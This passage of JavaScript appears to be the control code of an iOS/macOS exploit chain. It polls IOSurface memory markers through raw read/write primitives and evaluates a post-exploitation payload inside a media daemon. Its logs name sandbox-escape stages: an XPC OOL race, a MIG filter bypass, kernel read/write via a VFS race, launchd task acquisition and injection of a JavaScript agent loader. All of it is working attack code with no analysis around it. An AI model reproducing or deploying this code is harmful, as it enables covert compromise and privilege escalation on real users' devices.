    let pe_marker1 = 0n;
    let last_log_time = poll_start;
    while (Date.now() - poll_start < 300000) {
      let pm0 = uread64(surface_address + 0x3F00n);
      let pm1 = uread64(surface_address + 0x3F08n);
      let elapsed = Date.now() - poll_start;
      // Log every 10s or when marker changes
      if (elapsed - (last_log_time - poll_start) > 5000 || pm0 !== pe_marker0) {
        LOG(`[MPD] pe_main poll ${elapsed}ms: [0x3F00]=${pm0.hex()} [0x3F08]=${pm1.hex()} [0x3F10]=${uread64(surface_address + 0x3F10n).hex()} [0x3F18]=${uread64(surface_address + 0x3F18n).hex()} [0x3F20]=${uread64(surface_address + 0x3F20n).hex()} [0x3F28]=${uread64(surface_address + 0x3F28n).hex()} [0x3F30]=${uread64(surface_address + 0x3F30n).hex()} [0x3F38]=${uread64(surface_address + 0x3F38n).hex()} [0x3F40]=${uread64(surface_address + 0x3F40n).hex()} [0x3F48]=${uread64(surface_address + 0x3F48n).hex()} [0x3F50]=${uread64(surface_address + 0x3F50n).hex()} [0x3F58]=${uread64(surface_address + 0x3F58n).hex()} [0x3F5C]=${uread64(surface_address + 0x3F5Cn).hex()} [0x3F60]=${uread64(surface_address + 0x3F60n).hex()} [0x3F68]=${uread64(surface_address + 0x3F68n).hex()} [0x3F80]=${uread64(surface_address + 0x3F80n).hex()}`);
        pe_marker0 = pm0;
        pe_marker1 = pm1;
        last_log_time = Date.now();
      }
      // Check for terminal states
      if (pm0 === 0x4141414141414141n || pm0 === 0x4242424242424242n || // AAAA/BBBB
          pm0 === 0x4343434343434343n || pm0 === 0x4444444444444444n || // CCCC/DDDD
          pm0 === 0x4552524f52454545n || pm0 === 0x534547444f4e45n) {   // EERROR/SEGDONE
        LOG(`[MPD] pe_main reached terminal state: [0x3F00]=${pm0.hex()}`);
        pe_marker0 = pm0;
        pe_marker1 = pm1;
        break;
      }
      // Busy wait 2s
      let waitStart = Date.now();
      while (Date.now() - waitStart < 2000) {}
    }
    pe_marker0 = uread64(surface_address + 0x3F00n);
    pe_marker1 = uread64(surface_address + 0x3F08n);
    LOG(`[MPD] pe_main final: [0x3F00]=${pe_marker0.hex()} [0x3F08]=${pe_marker1.hex()} d2=${uread64(surface_address + 0x3F48n).hex()} elapsed=${Date.now()-poll_start}ms`);

    // Step 3: Load entry (synchronous, after pe_main completes)
    LOG("[MPD] SEG-EVAL: loading pe_main_entry...");
    let entry_raw = getJS('pe_main_entry.js').replace(/[^\x00-\x7f]/g, function(c) {
      if (c === '—') return '--';
      return '?';
    });
    // Inline IIFE strip for entry (small file, safe to strip)
    let entry_stripped = entry_raw;
    if (entry_stripped.startsWith('(() => {\n')) { entry_stripped = entry_stripped.substring(9); }
    entry_stripped = entry_stripped.replace(/\n\}\)\(\);\s*$/, '');
    LOG(`[MPD] SEG-EVAL: pe_main_entry.js ${entry_raw.length}→${entry_stripped.length} chars`);
    eval_code_on_mpd(entry_stripped, 'pe_main_entry', eval_base);
    // After entry, read final markers
    uwrite64(surface_address + 0x3F10n, 0x4643414c4c454e44n); // "FCALLEND"
    LOG("[MPD] sbx1 wrote FCALLEND marker to IOSurface[0x3F10]");
    pe_marker0 = uread64(surface_address + 0x3F00n);
    pe_marker1 = uread64(surface_address + 0x3F08n);
    let pe_marker_sbx1 = uread64(surface_address + 0x3F10n);
    LOG(`[MPD] pe_main IOSurface markers: [0x3F00]=${pe_marker0.hex()} [0x3F08]=${pe_marker1.hex()} [0x3F10(sbx1)]=${pe_marker_sbx1.hex()}`);
    let fob_markers0 = mpd_read64(new_func_offsets_buffer + 0x3F00n);
    let fob_markers1 = mpd_read64(new_func_offsets_buffer + 0x3F08n);
    LOG(`[MPD] pe_main func_offsets markers: [0x3F00]=${fob_markers0.hex()} [0x3F08]=${fob_markers1.hex()}`);
    // Post-entry: additional polling if pe_main is still running
    // Poll markers every 10s if pe_main is still running (any non-terminal state)
    let is_running = pe_marker0 === 0x4c4f414445523100n || pe_marker0 === 0x4c4f414445523200n || pe_marker0 === 0x5345473130303030n ||
      pe_marker0 === 0x5050505050505050n || pe_marker0 === 0x4141414141414141n ||
      (pe_marker0 === 0x4242424242424242n && (pe_marker1 === 0x4D4D4D4D4D4D4D4Dn || pe_marker1 === 0x5353535353535353n));
    if (is_running) {
      LOG("[MPD] pe_main still running, polling markers every 10s...");
      for (let poll = 1; poll <= 36; poll++) {
        let pStart = Date.now();
        while (Date.now() - pStart < 10000) { /* sleep 10s */ }
        let pm0 = uread64(surface_address + 0x3F00n);
        let pm1 = uread64(surface_address + 0x3F08n);
        let elapsed = Date.now() - poll_start;
        LOG(`[MPD] poll ${poll*10}s: [0x3F00]=${pm0.hex()} [0x3F08]=${pm1.hex()} elapsed=${elapsed}ms`);
        if (pm0 === 0x4343434343434343n || pm0 === 0x4444444444444444n || pm0 === 0x4c4f414445523300n || pm0 === 0x534547444f4e45n) {
          LOG("[MPD] Bundle/eval complete detected at offset 0x3F00, stopping poll");
          pe_marker0 = pm0;
          pe_marker1 = pm1;
          break;
        }
      }
    }
    function pe_log_marker(m) {
      switch(m) {
        case 0x5050505050505050n: LOG("[MPD] pe_main: pe() entered [PPPP]"); break;
        case 0x4141414141414141n: LOG("[MPD] pe_main: pe() returned OK [AAAA]"); break;
        case 0x4242424242424242n: LOG("[MPD] pe_main: Post-Exploitation stage reached [BBBB]"); break;
        case 0x4343434343434343n: LOG("[MPD] pe_main: webpack bundle done [CCCC]"); break;
        case 0x4444444444444444n: LOG("[MPD] pe_main: reached exit/complete [DDDD]"); break;
        case 0x4552524f52454545n: {
      LOG("[MPD] pe_main: ERROR thrown in main try block [EERROR]");
      // Read error details from IOSurface
      let err_seg = uread64(surface_address + 0x3F20n);
      let err_str_bytes = [];
      for (let ei = 0n; ei < 48n; ei++) {
        let b = uread8(surface_address + 0x3F28n + ei);
        if (b === 0n) break;
        err_str_bytes.push(Number(b));
      }
      let err_str = String.fromCharCode(...err_str_bytes);
      LOG(`[MPD] SEG-EVAL error: segment=${err_seg} error="${err_str}"`);
      break;
    }
        case 0x444941475f4f4b6en: LOG("[MPD] pe_main: DIAG_OK (pe_diag leftover)"); break;
        case 0x4545454545454545n: LOG("[MPD] pe_main: EEEE (pe_diag exception leftover)"); break;
        case 0x4c4f414445523100n: LOG("[MPD] pe_main: IOSurface loader started [LOADER1]"); break;
        case 0x4c4f414445523200n: LOG("[MPD] pe_main: IOSurface loader code built, eval() started [LOADER2]"); break;
        case 0x4c4f414445523300n: LOG("[MPD] pe_main: IOSurface loader eval() completed [LOADER3]"); break;
        case 0x5345473130303030n: LOG("[MPD] pe_main: SEG-EVAL loader started [SEG1000]"); break;
        case 0x534547444f4e45n: LOG("[MPD] pe_main: SEG-EVAL all segments done [SEGDONE]"); break;
        default: LOG(`[MPD] pe_main: unknown marker 0x${m.toString(16)}`);
      }
    }
    pe_log_marker(pe_marker0);
    // Log 0x3F08 sub-stage markers
    switch(pe_marker1) {
      case 0x5353535353535353n: LOG("[MPD] pe_main sub: start() entered [SSSS]"); break;
      case 0x4D4D4D4D4D4D4D4Dn: LOG("[MPD] pe_main sub: MigFilterBypass ready [MMMM]"); break;
      case 0x5252525252525252n: LOG("[MPD] pe_main sub: runPE success [RRRR]"); break;
      case 0x4C4C4C4C4C4C4C4Cn: LOG("[MPD] pe_main sub: launchdTask ready [LLLL]"); break;
      case 0x4949494949494949n: LOG("[MPD] pe_main sub: InjectJS agentLoader done [IIII]"); break;
      case 0x4646464646464646n: LOG("[MPD] pe_main sub: start() complete [FFFF]"); break;
      default: if (pe_marker1 != 0n) LOG(`[MPD] pe_main sub: unknown 0x${pe_marker1.toString(16)}`);
    }
    LOG("[DIAG] spawn_pe: done");
  }
  LOG("[DIAG] main flow: starting sbx1sbx1_interval");
  sbx1sbx1_interval = Date.now();
  let sbx1sbx1_succeeded = sbx1sbx1();
  sbx1sbx1_interval = Date.now() - sbx1sbx1_interval;
  LOG(`[profiler] Sbx1 EXP bypass took ${exp_bypass_interval} ms`);
  if (sbx1sbx1_succeeded) {
    LOG(`[profiler] Sbx1 took ${sbx1sbx1_interval} ms`);
  } else {
    LOG(`[profiler] Sbx1 failed in ${sbx1sbx1_interval} ms`);
  }
  LOG("[DIAG] main flow: sbx1sbx1 done, succeeded=" + sbx1sbx1_succeeded);
  if (sbx1sbx1_succeeded) {
    LOG("[DIAG] main flow: about to call spawn_pe()");
    try {
      spawn_pe();
      LOG("[DIAG] main flow: spawn_pe() returned normally");
    } catch(e) {
      LOG("[DIAG] main flow: spawn_pe() threw: " + e);
    }
  } else {
    // XPC OOL race failed — proceed directly to spawn_pe
    // pe_main.js handles its own kernel R/W via VFS race, no need for find_our_proc
    LOG("[SBX] XPC OOL race failed, proceeding directly to spawn_pe()");
    try {
      spawn_pe();
      LOG("[DIAG] spawn_pe() returned normally (fallback path)");
    } catch(e) {
      LOG("[DIAG] spawn_pe() threw (fallback path): " + e);
    }
  }
  LOG("[DIAG] main flow: about to cancel remaker_connection");
  try {
    LOG("closing remaker_connection: " + remaker_connection);
    xpc_connection_cancel(remaker_connection);
    LOG("[DIAG] main flow: remaker_connection cancelled");
  } catch(e) {
    LOG("[DIAG] main flow: cancel remaker failed: " + e);
  }
  LOG = function (msg) {
    print('sbx0: ' + msg);
  };
  sbx1_end = Date.now();
  LOG("ALL DONE!");
  //exit(0n);
})();
